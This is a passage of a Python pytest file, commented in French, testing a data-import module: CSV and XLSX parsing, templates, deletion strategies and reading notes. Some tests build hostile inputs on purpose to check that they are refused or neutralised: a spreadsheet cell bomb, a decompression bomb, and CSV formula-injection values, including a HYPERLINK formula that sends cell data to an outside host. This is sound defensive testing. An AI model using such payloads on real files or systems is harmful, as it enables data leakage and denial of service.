"""Module commun d'import (enabler 4f32c8c6), critère 4 : une cible factice
(schéma, clé, éléments en mémoire) s'importe avec le module commun, essai et
import compris, sans rien des référentiels."""

from __future__ import annotations

import csv
from collections.abc import Hashable
from dataclasses import replace
from pathlib import Path
from typing import Any

import pytest

from ossie_studio.imports import files
from ossie_studio.imports.declaration import (
    ALL,
    CREATED,
    KEEP,
    ImportDeclaration,
    check_declaration,
    dump_declaration,
    parse_declaration,
)
from ossie_studio.imports.engine import (
    BUDGET,
    KEPT_IN_ERROR,
    KEPT_IN_USE,
    KEPT_NOT_CREATED,
    KEPT_STRATEGY,
    ExampleError,
    created_after,
    deletion_plan,
    detect_paths,
    imported_items,
    read_example,
    report,
    run_template,
    transform,
)
from ossie_studio.imports.errors import ImportsError
from ossie_studio.imports.provenance import read_created, write_created
from ossie_studio.imports.target import ItemProblem

CSV = b"code;nom;poids\nA;Alpha;1\nB;Beta;-2\nC;Gamma;3\n"
TEMPLATE = '{"code": $.code, "nom": $.nom, "poids": $.poids#integer}'


class FakeTarget:
    """Un élément : un objet avec un `code` et un `poids` positif ; clé = code."""

    def check(self, produced: list[Any]) -> list[ItemProblem]:
        problems = []
        seen: set[str] = set()
        for i, item in enumerate(produced):
            if not isinstance(item.get("poids"), int | float) or item["poids"] <= 0:
                problems.append(
                    ItemProblem(i, "poids_invalide", "positif attendu", "poids", item["code"])
                )
            if item["code"] in seen:
                problems.append(ItemProblem(i, "cle_en_double", "", "", item["code"]))
            seen.add(item["code"])
        return problems

    def key(self, item: Any) -> Hashable | None:
        code = item.get("code") if isinstance(item, dict) else None
        return code if isinstance(code, str) else None

    def label(self, item: Any, index: int) -> str:
        return str(self.key(item) or f"#{index}")


DECL = ImportDeclaration("poids", "Poids", "csv", separator=";")
CURRENT = [{"code": "A", "nom": "Alpha", "poids": 1}, {"code": "Z", "nom": "Zêta", "poids": 9}]


def test_essai_rend_compte_par_la_cible() -> None:
    example = read_example(DECL, CSV)
    result = run_template(FakeTarget(), CURRENT, TEMPLATE, example)
    assert result["ok"] is False and result["lines"] == 3
    assert (result["new"], result["unchanged"], result["errors"]) == (1, 1, 1)
    [error] = result["error_details"]
    assert (error["where"], error["code"], error["field"], error["key"]) == (
        "ligne 3",
        "poids_invalide",
        "poids",
        "B",
    )


GOOD = CSV.replace(b"B;Beta;-2", b"B;Beta;2")


def test_fusion_et_strategies_de_suppression() -> None:
    """Ticket 6d36073b : fusion seulement ; l'absent (Z) suit la stratégie."""
    target = FakeTarget()
    # Aucune ligne valide : rien à écrire (ticket e55c6b19).
    refused = transform(target, TEMPLATE, read_example(DECL, b"code;nom;poids\nB;Beta;-2\n"))
    assert imported_items(target, CURRENT, refused, deletion_plan(target, [], refused)) is None
    done = transform(target, TEMPLATE, read_example(DECL, GOOD))
    keep = deletion_plan(target, CURRENT, done, KEEP)
    assert [(a.key, a.reason) for a in keep.kept] == [("Z", KEPT_STRATEGY)] and not keep.deleted
    merged = imported_items(target, CURRENT, done, keep)
    assert [i["code"] for i in merged or []] == ["A", "Z", "B", "C"]
    everything = deletion_plan(target, CURRENT, done, ALL)
    assert [a.key for a in everything.deleted] == ["Z"]
    assert [i["code"] for i in imported_items(target, CURRENT, done, everything) or []] == [
        "A",
        "B",
        "C",
    ]
    summary = report(target, CURRENT, done, everything)
    assert (summary["new"], summary["unchanged"], summary["deleted"]) == (2, 1, 1)
    # « Cet import a créé » : Z part s'il vient de cet import, reste sinon.
    mine = deletion_plan(target, CURRENT, done, CREATED, frozenset({"Z"}))
    assert [a.key for a in mine.deleted] == ["Z"]
    other = deletion_plan(target, CURRENT, done, CREATED, frozenset())
    assert [(a.key, a.reason) for a in other.kept] == [("Z", KEPT_NOT_CREATED)]
    kept = report(target, CURRENT, done, other)
    assert (kept["kept"], kept["deleted"]) == (1, 0)
    last = kept["differences"][-1]
    assert (last["key"], last["kind"], last["reason"]) == ("Z", "kept", KEPT_NOT_CREATED)


class UsingTarget(FakeTarget):
    """Un élément peut en utiliser d'autres (`utilise`, liste de codes), comme une
    relation vise ses extrémités."""

    def in_use(self, produced: list[Any], deleting: set[Hashable]) -> dict[Hashable, list[Any]]:
        final = [*produced, *(i for i in self.current if i["code"] not in deleting)]
        found: dict[Hashable, list[Any]] = {}
        for key in deleting:
            users = [i["code"] for i in final if key in i.get("utilise", [])]
            if users:
                found[key] = [{"key": u} for u in users]
        return found

    def __init__(self, current: list[Any]) -> None:
        self.current = current


def test_element_utilise_garde_et_etat_final() -> None:
    """Un absent encore utilisé par un élément qui reste est gardé ; utilisé par un
    élément supprimé dans le même import, il part ; un gardé retient ce qu'il utilise."""
    current = [
        {"code": "A", "nom": "Alpha", "poids": 1},
        {"code": "U", "nom": "Utilisé", "poids": 1},
        {"code": "V", "nom": "Utilisé par un absent", "poids": 1},
        {"code": "W", "nom": "Absent qui utilise V", "poids": 1, "utilise": ["V"]},
        {"code": "M", "nom": "Main", "poids": 1, "utilise": ["U"]},
    ]
    target = UsingTarget(current)
    file = b"code;nom;poids\nA;Alpha;1\n"
    done = transform(target, TEMPLATE, read_example(DECL, file))
    plan = deletion_plan(target, current, done, ALL)
    # M (absent) part ; donc U, qu'il utilisait, part aussi : l'état final compte.
    assert sorted(a.key for a in plan.deleted) == ["M", "U", "V", "W"]
    # M créé à la main, gardé (« cet import a créé ») : il retient U.
    created = frozenset({"U", "V", "W"})
    plan = deletion_plan(target, current, done, CREATED, created)
    assert sorted(a.key for a in plan.deleted) == ["V", "W"]
    assert {(a.key, a.reason) for a in plan.kept} == {
        ("M", KEPT_NOT_CREATED),
        ("U", KEPT_IN_USE),
    }
    [used] = plan.in_use
    assert used.usages == ({"key": "M"},)
    summary = report(target, current, done, plan)
    assert (summary["deleted"], summary["kept"], summary["kept_in_use"]) == (2, 2, 1)
    items = imported_items(target, current, done, plan) or []
    assert sorted(i["code"] for i in items) == ["A", "M", "U"]
    # Provenance : ce qui existe encore de ce qu'il avait créé, plus ses créations.
    assert created_after(target, current, items, created) == {"U"}
    assert created_after(target, [], items, frozenset()) == {"A", "M", "U"}


def test_provenance_et_ancien_remplacement(tmp_path: Path) -> None:
    write_created(tmp_path, "x/imports", "poids", {"B", "A"})
    assert (tmp_path / "x/imports/poids.provenance.yaml").read_text() == "created:\n- A\n- B\n"
    assert read_created(tmp_path, "x/imports", "poids") == {"A", "B"}
    write_created(tmp_path, "r/imports", "pays", {("FR", "75")})
    assert read_created(tmp_path, "r/imports", "pays") == {("FR", "75")}
    write_created(tmp_path, "x/imports", "poids", set())
    assert not (tmp_path / "x/imports/poids.provenance.yaml").exists()
    # Un import enregistré en remplacement garde son comportement : tous les absents.
    assert parse_declaration("p", "label: P\nformat: csv\nmode: replace\n").deletion == ALL
    assert parse_declaration("p", "label: P\nformat: csv\n").deletion == KEEP
    created = parse_declaration(
        "p", dump_declaration(ImportDeclaration("p", "P", "csv", deletion=CREATED))
    )
    assert created.deletion == CREATED


def test_fichiers_d_un_import_dans_un_dossier_quelconque(tmp_path: Path) -> None:
    folder = "domaine/x/imports"
    written = files.write_import(tmp_path, folder, DECL, TEMPLATE, CSV, create=True)
    assert files.read_import(tmp_path, folder, "poids") == written
    assert files.import_paths(folder, DECL) == [
        "domaine/x/imports/poids.yaml",
        "domaine/x/imports/poids.jslt",
        "domaine/x/imports/poids.exemple.csv",
    ]
    with pytest.raises(ImportsError) as taken:
        files.write_import(tmp_path, folder, DECL, TEMPLATE, CSV, create=True)
    assert taken.value.code == "import_slug_taken"
    files.delete_import(tmp_path, folder, "poids")
    assert files.read_imports(tmp_path, folder) == []


# --- Excel (ticket 6f6066e9) et colonnes (ticket 221d832b) -------------------------------


def _xlsx(sheets: dict[str, list[list[Any]]]) -> bytes:
    import io

    import openpyxl

    book = openpyxl.Workbook()
    book.remove(book.active)
    for name, rows in sheets.items():
        sheet = book.create_sheet(name)
        for row in rows:
            sheet.append(row)
    out = io.BytesIO()
    book.save(out)
    return out.getvalue()


def test_xlsx_une_feuille_avec_en_tete() -> None:
    from datetime import date

    raw = _xlsx(
        {"Feuil1": [["cle", "poids", "le"], ["A", 1, date(2026, 11, 27)], ["B", 2.5, None]]}
    )
    decl = ImportDeclaration("x", "X", "xlsx")
    example = read_example(decl, raw)
    assert example.columns == ["cle", "poids", "le"]
    assert [r.data for r in example.records] == [
        {"cle": "A", "poids": 1, "le": "2026-11-27T00:00:00"},
        {"cle": "B", "poids": 2.5, "le": ""},
    ]
    assert example.records[0].where == "ligne 2"
    no_header = read_example(ImportDeclaration("x", "X", "xlsx", header=False), raw)
    assert no_header.columns == ["col1", "col2", "col3"] and len(no_header.records) == 3


def test_xlsx_plusieurs_feuilles_demande_laquelle() -> None:
    from ossie_studio.imports.engine import ExampleError, sheet_names

    raw = _xlsx({"Pays": [["code"], ["FR"]], "Canaux": [["canal"], ["web"], ["mobile"]]})
    assert sheet_names(raw) == ["Pays", "Canaux"]
    with pytest.raises(ExampleError) as missing:
        read_example(ImportDeclaration("x", "X", "xlsx"), raw)
    assert missing.value.code == "example_sheet_required" and "Canaux" in missing.value.detail
    canaux = read_example(ImportDeclaration("x", "X", "xlsx", sheet="Canaux"), raw)
    assert [r.data["canal"] for r in canaux.records] == ["web", "mobile"]
    with pytest.raises(ExampleError) as bad:
        read_example(ImportDeclaration("x", "X", "xlsx"), b"pas un classeur")
    assert bad.value.code == "example_xlsx"


def _rewrite_sheet(raw: bytes, edit: Any, extra: dict[str, bytes] | None = None) -> bytes:
    """Le classeur `raw` dont le XML de la première feuille passe par `edit`."""
    import io
    import zipfile

    out = io.BytesIO()
    with (
        zipfile.ZipFile(io.BytesIO(raw)) as src,
        zipfile.ZipFile(out, "w", zipfile.ZIP_DEFLATED) as dst,
    ):
        for info in src.infolist():
            data = src.read(info)
            if info.filename == "xl/worksheets/sheet1.xml":
                data = edit(data)
            dst.writestr(info.filename, data)
        for name, data in (extra or {}).items():
            dst.writestr(name, data)
    return out.getvalue()


def test_xlsx_bombe_de_cellules_refusee() -> None:
    """Ticket 2efcb691 : une cellule en colonne XFD sur chaque ligne d'un petit fichier
    ferait combler des milliards de cellules ; refus nommé une fois la borne passée."""
    import re

    rows = "".join(
        f'<row r="{n}"><c r="XFD{n}" t="inlineStr"><is><t>x</t></is></c></row>'
        for n in range(1, 400)
    )

    def bomb(xml: bytes) -> bytes:
        return re.sub(
            rb"<sheetData>.*</sheetData>|<sheetData/>",
            f"<sheetData>{rows}</sheetData>".encode(),
            xml,
            flags=re.S,
        )

    raw = _rewrite_sheet(_xlsx({"Feuil1": [["a"]]}), bomb)
    assert len(raw) < 20_000
    with pytest.raises(ExampleError) as refused:
        read_example(ImportDeclaration("x", "X", "xlsx"), raw)
    assert refused.value.code == "example_xlsx_too_large"


def test_xlsx_zone_declaree_immense_ignoree() -> None:
    """Ticket 2efcb691 : une feuille de deux lignes qui déclare `A1:XFD1048576` n'est pas
    comblée jusque-là : elle se lit comme ses vraies cellules."""
    import re

    def huge(xml: bytes) -> bytes:
        return re.sub(rb'<dimension ref="[^"]*"/>', b'<dimension ref="A1:XFD1048576"/>', xml)

    raw = _rewrite_sheet(_xlsx({"Feuil1": [["cle", "poids"], ["A", 1]]}), huge)
    example = read_example(ImportDeclaration("x", "X", "xlsx"), raw)
    assert example.columns == ["cle", "poids"]
    assert [r.data for r in example.records] == [{"cle": "A", "poids": 1}]


def test_xlsx_archive_trop_lourde_une_fois_decompressee(monkeypatch: pytest.MonkeyPatch) -> None:
    """Ticket 2efcb691 : la taille décompressée de l'archive est bornée avant ouverture,
    pour la lecture des feuilles comme pour celle des lignes."""
    from ossie_studio.imports import engine

    monkeypatch.setattr(engine, "XLSX_MAX_UNPACKED_BYTES", 1024 * 1024)
    raw = _rewrite_sheet(
        _xlsx({"Feuil1": [["a"], ["1"]]}), lambda xml: xml, {"xl/media/vide.bin": b"\0" * 2_000_000}
    )
    assert len(raw) < 100_000
    for read in (
        engine.sheet_names,
        lambda r: read_example(ImportDeclaration("x", "X", "xlsx"), r),
    ):
        with pytest.raises(ExampleError) as refused:
            read(raw)
        assert refused.value.code == "example_xlsx_too_large"


def test_colonnes_comparees_aux_proprietes() -> None:
    from ossie_studio.imports.columns import compare, infer_type, property_name

    assert property_name("Réduction (pct)") == "reduction_pct"
    assert property_name("2e adresse") == "c_2e_adresse"
    rows = compare(["Pays", "Canal", "Réduction (pct)"], ["pays", "canal"])
    assert [(r["column"], r["property"], r["proposed"]) for r in rows] == [
        ("Pays", "pays", "pays"),
        ("Canal", "canal", "canal"),
        ("Réduction (pct)", None, "reduction_pct"),
    ]
    assert infer_type(["3", "12", ""]) == "integer"
    assert infer_type([1, 2.5]) == "number"
    assert infer_type(["true", "false"]) == "boolean"
    assert infer_type(["FR", "3"]) == "string"


def test_resoudre_le_template() -> None:
    """Ticket 0598c41b : toutes les propriétés, la colonne qui correspond, sinon null ;
    la conversion quand le type diffère ; le template s'analyse."""
    from ossie_studio.imports.columns import resolve_template
    from ossie_studio.imports.engine import check_template

    flat = resolve_template(
        [("pays", "string"), ("canal", "string"), ("reduction", "integer")],
        None,
        {"Pays": ["FR"], "Canal": ["web"], "Reduction": ["2"]},
    )
    assert (
        flat == '{\n  "pays": $.Pays,\n  "canal": $.Canal,\n  "reduction": $.Reduction#integer\n}\n'
    )
    assert check_template(flat) == []
    # xlsx : les nombres arrivent comme nombres, aucune conversion ; un texte
    # attendu pour un nombre lu est converti.
    nested = resolve_template(
        [("cle", "string"), ("nom", "string"), ("documentation", "string")],
        ("proprietes", [("criticite", "string"), ("poids", "number"), ("code", "string")]),
        {"cle": ["A"], "Nom": ["x"], "Poids": [3], "Code": [12]},
    )
    assert '"documentation": null' in nested and '"criticite": null' in nested
    assert '"poids": $.Poids,' in nested and '"code": $.Code#string' in nested
    assert check_template(nested) == []
    empty = resolve_template([("a", "string")], None, {"Autre": ["x"]})
    assert '"a": null' in empty


def test_correspondances_choisies_a_la_main() -> None:
    """Ticket 47716786 : un choix l'emporte sur le nom, "" ignore la colonne, un choix
    vers une propriété disparue est ignoré ; la résolution suit les choix."""
    from ossie_studio.imports.columns import compare, effective_mapping, resolve_template

    props = ["pays", "canal", "reduction"]
    cols = ["Pays", "Canal", "Durée"]
    assert effective_mapping(cols, props, {"Durée": "reduction", "Canal": ""}) == {
        "Pays": "pays",
        "Canal": None,
        "Durée": "reduction",
    }
    # La propriété prise par un choix n'est plus attribuée par le nom.
    assert effective_mapping(["Pays", "Code"], props, {"Code": "pays"}) == {
        "Pays": None,
        "Code": "pays",
    }
    assert effective_mapping(cols, props, {"Durée": "disparue"})["Durée"] is None
    rows = compare(cols, props, {"Durée": "reduction"})
    assert [(r["property"], r["chosen"]) for r in rows] == [
        ("pays", False),
        ("canal", False),
        ("reduction", True),
    ]
    resolved = resolve_template(
        [("pays", "string"), ("canal", "string"), ("reduction", "integer")],
        None,
        {"Pays": ["FR"], "Canal": ["web"], "Durée": ["2"]},
        {"Durée": "reduction", "Canal": ""},
    )
    assert (
        resolved == '{\n  "pays": $.Pays,\n  "canal": null,\n  "reduction": $["Durée"]#integer\n}\n'
    )


# --- Import partiel (ticket e55c6b19) ---------------------------------------------------------


def test_les_lignes_correctes_sont_ecrites_malgre_les_erreurs() -> None:
    """Critère 1 : B est en erreur, A et C s'écrivent ; le compte rendu le dit."""
    target = FakeTarget()
    done = transform(target, TEMPLATE, read_example(DECL, CSV))
    assert done.writable and not done.ok
    plan = deletion_plan(target, CURRENT, done, KEEP)
    assert [i["code"] for i in imported_items(target, CURRENT, done, plan) or []] == [
        "A",
        "Z",
        "C",
    ]
    summary = report(target, CURRENT, done, plan)
    assert (summary["ok"], summary["partial"], summary["errors"]) == (False, True, 1)
    assert (summary["new"], summary["unchanged"]) == (1, 1)


def test_une_ligne_en_erreur_ne_fait_pas_supprimer_ce_qu_elle_visait() -> None:
    """Critère 4 : Z, existant, est en erreur dans le fichier ; « tout supprimer »
    le garde (raison `line_in_error`) ; Y, absent du fichier, part."""
    target = FakeTarget()
    current = [*CURRENT, {"code": "Y", "nom": "Ypsilon", "poids": 1}]
    done = transform(target, TEMPLATE, read_example(DECL, b"code;nom;poids\nA;Alpha;1\nZ;Z;0\n"))
    plan = deletion_plan(target, current, done, ALL)
    assert [a.key for a in plan.deleted] == ["Y"]
    assert [(a.key, a.reason) for a in plan.kept] == [("Z", KEPT_IN_ERROR)]
    items = imported_items(target, current, done, plan) or []
    assert [i["code"] for i in items] == ["A", "Z"] and items[1]["poids"] == 9


def test_ligne_sans_cle_connue_aucune_suppression() -> None:
    """Une ligne dont le template échoue ne dit pas quelle clé elle visait : rien
    n'est supprimé, mais les lignes valides s'écrivent."""
    target = FakeTarget()
    done = transform(target, TEMPLATE, read_example(DECL, b"code;nom;poids\nA;Alpha;1\nQ;Q;x\n"))
    assert done.writable and done.unkeyed
    plan = deletion_plan(target, CURRENT, done, ALL)
    assert not plan.deleted and [(a.key, a.reason) for a in plan.kept] == [("Z", KEPT_IN_ERROR)]


class LinkedTarget(FakeTarget):
    """Un élément peut viser un autre élément de la même liste (`vers`)."""

    def check(self, produced: list[Any]) -> list[ItemProblem]:
        problems = super().check(produced)
        codes = {i["code"] for i in produced}
        for i, item in enumerate(produced):
            if item.get("vers") and item["vers"] not in codes:
                problems.append(ItemProblem(i, "cible_absente", "cible absente", "vers"))
        return problems


def test_cascade_une_ligne_qui_visait_une_ligne_ecartee_l_est_aussi() -> None:
    """Critère 3 : B est en erreur ; C vise B, il est écarté au tour suivant, avec
    son message ; D vise A et s'écrit."""
    template = '{"code": $.code, "nom": $.code, "poids": $.poids#integer, "vers": $.vers}'
    file = b"code;poids;vers\nA;1;\nB;-1;\nC;1;B\nD;1;A\n"
    target = LinkedTarget()
    done = transform(target, template, read_example(DECL, file))
    assert [(e["where"], e["code"]) for e in done.errors] == [
        ("ligne 3", "poids_invalide"),
        ("ligne 4", "cible_absente"),
    ]
    assert [v["code"] for _i, v in done.valid()] == ["A", "D"]


def test_une_colonne_accentuee_est_proposee_entre_crochets() -> None:
    """Bug c4fe7e41 : l'éditeur JSLT n'accepte après le point que l'ASCII ; `$.Libellé`
    y était rejeté et disparaissait de l'auto-complétion."""
    raw = "Nom;Libellé;Date de début;Fréquence\nA;x;2026;mensuelle\n".encode()
    paths = [p["path"] for p in detect_paths(read_example(DECL, raw))]
    assert paths == ["$.Nom", '$["Libellé"]', '$["Date de début"]', '$["Fréquence"]']


# Ticket 42aaef3a : CSV « Macintosh » (CR seuls), séparateur invalide, encodage
# « undefined », JSON trop imbriqué : une exception non nommée donnait une erreur 500.
@pytest.mark.parametrize("eol", [b"\r", b"\r\n", b"\n"])
def test_csv_fins_de_ligne_toutes_lues(eol: bytes) -> None:
    example = read_example(DECL, eol.join([b"a;b", b"1;2", b"3;4", b""]))
    assert example.columns == ["a", "b"]
    assert [r.data for r in example.records] == [{"a": "1", "b": "2"}, {"a": "3", "b": "4"}]


@pytest.mark.parametrize("eol", [b"\r", b"\r\n", b"\n"])
def test_csv_saut_de_ligne_entre_guillemets_reste_un_champ(eol: bytes) -> None:
    raw = eol.join([b"a;b", b'"ligne 1\nligne 2";x', b""])
    assert [r.data for r in read_example(DECL, raw).records] == [
        {"a": "ligne 1\nligne 2", "b": "x"}
    ]


@pytest.mark.parametrize("separator", ["", "\\t", '"', "\r", "\n"])
def test_separateur_invalide_refus_nomme(separator: str) -> None:
    with pytest.raises(ExampleError) as refused:
        read_example(replace(DECL, separator=separator), b"a;b\n1;2\n")
    assert refused.value.code == "example_separator"
    assert [p.code for p in check_declaration(replace(DECL, separator=separator))] == [
        "import_separator_invalid"
    ]


def test_autre_erreur_du_module_csv_refus_nomme() -> None:
    raw = b'a;b\n"' + b"x" * (csv.field_size_limit() + 1) + b'";y\n'
    with pytest.raises(ExampleError) as refused:
        read_example(DECL, raw)
    assert refused.value.code == "example_csv" and "field larger" in refused.value.detail


def test_encodage_undefined_et_json_trop_imbrique_refus_nommes() -> None:
    with pytest.raises(ExampleError) as encoding:
        read_example(replace(DECL, encoding="undefined"), b"a;b\n")
    assert encoding.value.code == "example_encoding"
    with pytest.raises(ExampleError) as nested:
        read_example(ImportDeclaration("p", "P", "json"), b"[" * 100000 + b"]" * 100000)
    assert nested.value.code == "example_json"


# Décision de Gael (ticket a05d54fb) : deux colonnes de même en-tête — la seconde est
# renommée par son rang de doublon (`date_2`, `date_3`…), une note de lecture le dit.
# Avant, la valeur de la première était perdue sans un mot.


def _notes(example: Any) -> list[tuple[str, str, int]]:
    return [(n.column, n.renamed, n.position) for n in example.notes]


def test_en_tete_en_double_seconde_colonne_renommee_rien_perdu() -> None:
    example = read_example(DECL, b"code;date;montant;date\nA;2024-01-01;10;2024-02-01\n")
    assert example.columns == ["code", "date", "montant", "date_2"]
    assert example.records[0].data == {
        "code": "A",
        "date": "2024-01-01",
        "montant": "10",
        "date_2": "2024-02-01",
    }
    assert _notes(example) == [("date", "date_2", 4)]
    assert example.notes[0].payload() == {
        "code": "header_renamed",
        "column": "date",
        "renamed": "date_2",
        "position": 4,
    }


def test_en_tete_trois_fois_rang_de_doublon() -> None:
    example = read_example(DECL, b"a;a;a\n1;2;3\n")
    assert example.columns == ["a", "a_2", "a_3"]
    assert example.records[0].data == {"a": "1", "a_2": "2", "a_3": "3"}
    assert _notes(example) == [("a", "a_2", 2), ("a", "a_3", 3)]


def test_en_tete_renomme_ne_prend_jamais_le_nom_d_une_vraie_colonne() -> None:
    """`date;date;date_2` : `date_2` est un vrai en-tête, il garde son nom ; le doublon
    prend le rang suivant libre. Aucune valeur perdue."""
    example = read_example(DECL, b"date;date;date_2\n1;2;3\n")
    assert example.columns == ["date", "date_3", "date_2"]
    assert example.records[0].data == {"date": "1", "date_3": "2", "date_2": "3"}
    assert _notes(example) == [("date", "date_3", 2)]


def test_en_tetes_qui_ne_different_que_par_les_espaces_de_bord_sont_un_doublon() -> None:
    example = read_example(DECL, b"date; date \n1;2\n")
    assert example.columns == ["date", "date_2"]
    assert example.records[0].data == {"date": "1", "date_2": "2"}


def test_en_tete_egal_au_nom_donne_d_office_a_une_colonne_sans_en_tete() -> None:
    example = read_example(DECL, b"col2;\n1;2\n")
    assert example.columns == ["col2", "col2_2"]
    assert example.records[0].data == {"col2": "1", "col2_2": "2"}


def test_sans_en_tete_rien_ne_change_aucune_note() -> None:
    example = read_example(replace(DECL, header=False), b"a;a\n1;2\n")
    assert example.columns == ["col1", "col2"] and example.notes == []


def test_en_tete_sans_doublon_aucune_note() -> None:
    assert read_example(DECL, CSV).notes == []


def test_renommage_stable_d_un_fichier_a_l_autre() -> None:
    first = read_example(DECL, b"date;x;date\n1;2;3\n")
    other = read_example(DECL, b"date;x;date\n9;8;7\n4;5;6\n")
    assert first.columns == other.columns == ["date", "x", "date_2"]


def test_xlsx_en_tete_en_double_seconde_colonne_renommee() -> None:
    raw = _xlsx({"Feuil1": [["code", "date", "date"], ["A", "d1", "d2"]]})
    example = read_example(ImportDeclaration("x", "X", "xlsx"), raw)
    assert example.columns == ["code", "date", "date_2"]
    assert example.records[0].data == {"code": "A", "date": "d1", "date_2": "d2"}
    assert _notes(example) == [("date", "date_2", 3)]


def test_note_de_lecture_dans_l_apercu_et_dans_le_compte_rendu() -> None:
    from ossie_studio.imports.engine import preview

    raw = b"code;nom;poids;nom\nA;Alpha;1;Autre\n"
    example = read_example(DECL, raw)
    expected = [{"code": "header_renamed", "column": "nom", "renamed": "nom_2", "position": 4}]
    assert preview(example)["notes"] == expected
    assert run_template(FakeTarget(), CURRENT, TEMPLATE, example)["reading_notes"] == expected
    assert (
        run_template(FakeTarget(), CURRENT, TEMPLATE, read_example(DECL, CSV))["reading_notes"]
        == []
    )


# Décision de Gael du 11/12/2026 (ticket bc637374) : une ligne plus longue que l'en-tête
# est lue, et une note de lecture dit quelles lignes ont des cellules en trop (les cinq
# premières, et leur nombre). Avant, ces cellules étaient écartées sans un mot.


def test_ligne_plus_longue_que_l_en_tete_note_de_lecture() -> None:
    from ossie_studio.imports.engine import preview

    raw = b"code;libelle\nA;Client;note oubliee\nB;Fournisseur\nC;Autre;x;y\n"
    example = read_example(DECL, raw)
    assert example.columns == ["code", "libelle"]
    assert [r.data for r in example.records] == [
        {"code": "A", "libelle": "Client"},
        {"code": "B", "libelle": "Fournisseur"},
        {"code": "C", "libelle": "Autre"},
    ]
    expected = [{"code": "extra_cells", "lines": [2, 4], "count": 2, "columns": 2}]
    assert preview(example)["notes"] == expected
    assert run_template(FakeTarget(), CURRENT, TEMPLATE, example)["reading_notes"] == expected


def test_cellules_en_trop_cinq_premieres_lignes_et_leur_nombre() -> None:
    raw = b"a;b\n" + b"".join(b"%d;x;trop\n" % i for i in range(8))
    (note,) = read_example(DECL, raw).notes
    assert note.payload() == {
        "code": "extra_cells",
        "lines": [2, 3, 4, 5, 6],
        "count": 8,
        "columns": 2,
    }


def test_cellules_vides_en_fin_de_ligne_aucune_note() -> None:
    """Un export qui laisse traîner des séparateurs vides en fin de ligne ne perd rien :
    aucune note."""
    example = read_example(DECL, b"a;b\n1;2;;\n3;4; \n")
    assert example.notes == []
    assert [r.data for r in example.records] == [{"a": "1", "b": "2"}, {"a": "3", "b": "4"}]


def test_ligne_plus_courte_que_l_en_tete_inchangee() -> None:
    example = read_example(DECL, b"a;b;c\n1\n")
    assert example.records[0].data == {"a": "1", "b": "", "c": ""} and example.notes == []


def test_xlsx_ligne_plus_longue_que_l_en_tete_rien_perdu() -> None:
    """Une feuille a la même largeur à chaque ligne : la cellule au-delà de l'en-tête est
    lue sous le nom donné d'office à une colonne sans en-tête (`col3`), rien ne se perd."""
    raw = _xlsx({"Feuil1": [["code", "date"], ["A", "d1", "lue"], ["B", "d2"]]})
    example = read_example(ImportDeclaration("x", "X", "xlsx"), raw)
    assert example.records[0].data == {"code": "A", "date": "d1", "col3": "lue"}
    assert example.notes == []


def test_en_tete_en_double_et_cellules_en_trop_deux_notes() -> None:
    example = read_example(DECL, b"a;a\n1;2;3\n")
    assert [n.payload()["code"] for n in example.notes] == ["header_renamed", "extra_cells"]


def test_csv_des_erreurs_neutralise_les_formules() -> None:
    """Ticket a76b22ef : une valeur importée qui commence par un caractère de formule sort
    du CSV des erreurs écrite comme du texte (apostrophe) ; les autres sont inchangées."""
    from ossie_studio.imports.engine import Example, Record, Transformed
    from ossie_studio.imports.error_report import errors_csv

    data = {
        "cle": "=1+1",
        "lien": '=HYPERLINK("https://example.com/?d="&A1;"Voir")',
        "plus": "+1",
        "moins": "-2",
        "arobase": "@SUM(A1)",
        "tab": "\tx",
        "ordinaire": "Livre 1",
        "egal": "a=b",
    }
    example = Example([Record(data, "ligne 2")], list(data))
    done = Transformed([], errors=[{"where": "ligne 2", "message": "=cause", "field": ""}])
    rows = list(
        csv.reader(errors_csv(done, example).removeprefix("\ufeff").splitlines(), delimiter=";")
    )
    assert rows[1] == [
        "2",
        "'=cause",
        "'=1+1",
        '\'=HYPERLINK("https://example.com/?d="&A1;"Voir")',
        "'+1",
        "'-2",
        "'@SUM(A1)",
        "'\tx",
        "Livre 1",
        "a=b",
    ]


# --- Ticket C1 : un lot non évalué refuse tout l'import ---------------------------------------


def _failing_run(monkeypatch: pytest.MonkeyPatch, failing: set[int]) -> list[int]:
    """Remplace l'évaluation par lots : le lot de rang `failing` (1, 2…) échoue comme
    une évaluation occupée, les autres sont évalués (dans le processus du test)."""
    from ossie_studio import jslt_sandbox
    from ossie_studio.jslt_jobs import records

    calls: list[int] = []

    def run(name: str, args: tuple[Any, ...], seconds: float) -> Any:
        calls.append(len(calls) + 1)
        if calls[-1] in failing:
            raise jslt_sandbox.SandboxError(jslt_sandbox.BUSY)
        return records(*args)

    monkeypatch.setattr(jslt_sandbox, "run", run)
    return calls


def _numbered(count: int) -> bytes:
    return ("code;poids\n" + "".join(f"C{i};{i + 1}\n" for i in range(count))).encode()


NUMBERED = '{"code": $.code, "poids": $.poids#integer}'


@pytest.mark.parametrize(
    ("count", "failing"),
    [(450, {2}), (450, {1}), (450, {3}), (200, {1}), (201, {2}), (201, {1})],
)
def test_un_lot_non_evalue_refuse_tout_l_import(
    monkeypatch: pytest.MonkeyPatch, count: int, failing: set[int]
) -> None:
    from ossie_studio import jslt_sandbox

    _failing_run(monkeypatch, failing)
    target = FakeTarget()
    done = transform(target, NUMBERED, read_example(DECL, _numbered(count)))
    assert done.evaluation_failure == jslt_sandbox.BUSY
    assert not done.writable
    plan = deletion_plan(target, CURRENT, done, ALL)
    assert imported_items(target, CURRENT, done, plan) is None
    refused = report(target, CURRENT, done)
    assert refused["ok"] is False and refused["partial"] is False
    assert refused["evaluation_failure"] == jslt_sandbox.BUSY
    assert {g["code"] for g in refused["error_groups"]} >= {"template_evaluation"}
    assert any(
        e["code"] == "template_evaluation" and e["message"] == jslt_sandbox.BUSY
        for e in done.errors
    )
    # L'essai donne le même refus : aucune suppression calculée.
    _failing_run(monkeypatch, failing)
    tried = run_template(target, CURRENT, NUMBERED, read_example(DECL, _numbered(count)))
    assert tried["partial"] is False and tried["deleted"] == 0


def test_relance_quand_l_evaluation_fonctionne_ecrit_tout(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    _failing_run(monkeypatch, set())
    target = FakeTarget()
    done = transform(target, NUMBERED, read_example(DECL, _numbered(450)))
    assert done.evaluation_failure is None and done.ok
    items = imported_items(target, [], done, deletion_plan(target, [], done, ALL))
    assert items is not None and len(items) == 450


class EvaluatingTarget(FakeTarget):
    """Une cible qui évalue à sa façon (comme la cartographie) ; le deuxième lot échoue."""

    def __init__(self) -> None:
        self.calls = 0

    def evaluator(self, source: str) -> Any:
        from ossie_studio import jslt_sandbox
        from ossie_studio.jslt_jobs import records

